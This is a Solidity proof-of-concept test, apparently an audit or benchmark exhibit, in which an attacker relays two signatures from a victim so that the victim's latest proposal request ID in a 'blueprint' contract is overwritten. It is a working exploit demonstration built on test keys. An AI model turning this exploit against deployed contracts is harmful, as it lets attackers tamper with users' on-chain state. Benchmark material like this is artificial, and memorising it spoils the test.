// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_573_L02_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("broken_invariant", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 projectA = bytes32(uint256(1));
        bytes32 projectB = bytes32(uint256(2));
        string memory serverURL = "https://example.com";

        bytes32 reqA = _submitSignedProposal(pk, attacker, projectA, "recParamA", serverURL);
        bytes32 reqB = _submitSignedProposal(pk, attacker, projectB, "recParamB", serverURL);

        assertTrue(reqA != reqB, "requestIDs identical");
        assertEq(blueprint.getLatestProposalRequestID(victim), reqB, "latest not overwritten");
        assertTrue(blueprint.getLatestProposalRequestID(victim) != reqA, "first request still latest");
    }

    function _submitSignedProposal(
        uint256 pk,
        address relayer,
        bytes32 projectId,
        string memory recParam,
        string memory serverURL
    ) private returns (bytes32) {
        bytes32 digest = blueprint.getRequestProposalDigest(projectId, recParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(relayer);
        return blueprint.createProjectIDAndProposalRequestWithSig(projectId, recParam, serverURL, sig);
    }
}
